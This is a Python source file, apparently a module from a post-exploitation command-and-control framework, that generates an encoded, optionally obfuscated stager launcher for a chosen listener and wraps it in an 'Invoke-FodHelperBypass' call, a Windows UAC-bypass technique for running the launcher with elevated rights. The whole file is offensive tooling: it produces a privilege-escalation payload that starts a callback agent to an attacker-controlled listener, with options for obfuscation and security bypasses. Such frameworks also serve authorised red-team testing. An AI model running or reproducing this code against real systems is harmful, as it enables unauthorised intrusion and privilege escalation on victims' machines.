from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        command_param = params.get("Command", "")
        listener_name = params.get("Listener", "")
        language = params.get("Language", "powershell")
        obf = params.get("Obfuscate", False)
        obf_cmd = params.get("ObfuscateCommand", "")
        bypasses = params.get("Bypasses", "")
        user_agent = params.get("UserAgent", "default")
        proxy = params.get("Proxy", "default")
        proxy_creds = params.get("ProxyCreds", "default")

        if listener_name:
            lang = language.lower()

            if not context.main_menu.listenersv2.get_active_listener_by_name(
                listener_name
            ):
                raise ModuleValidationException(
                    f"[!] Invalid listener: {listener_name}"
                )

            if lang == "powershell":
                launcher = context.main_menu.stagergenv2.generate_launcher(
                    listener_name=listener_name,
                    language="powershell",
                    encode=True,
                    obfuscate=obf,
                    obfuscation_command=obf_cmd,
                    user_agent=user_agent,
                    proxy=proxy,
                    proxy_creds=proxy_creds,
                    bypasses=bypasses,
                )
            elif lang in ("csharp", "ironpython"):
                launcher = context.main_menu.stagergenv2.generate_exe_oneliner(
                    language=lang,
                    obfuscate=obf,
                    obfuscation_command=obf_cmd,
                    encode=True,
                    listener_name=listener_name,
                )
            elif lang == "go":
                launcher = context.main_menu.stagergenv2.generate_go_exe_oneliner(
                    language=lang,
                    obfuscate=obf,
                    obfuscation_command=obf_cmd,
                    encode=True,
                    listener_name=listener_name,
                )
            else:
                raise ModuleValidationException(f"Language '{language}' not supported.")

            if not launcher:
                raise ModuleValidationException(
                    "[!] Error in launcher command generation."
                )
        else:
            if not command_param:
                raise ModuleValidationException(
                    "Either Listener or Command must be specified."
                )
            launcher = command_param

        enc_script = launcher.split(" ")[-1]

        script_end = f'Invoke-FodHelperBypass -Command "{enc_script}"'

        return context.finish(script_end)
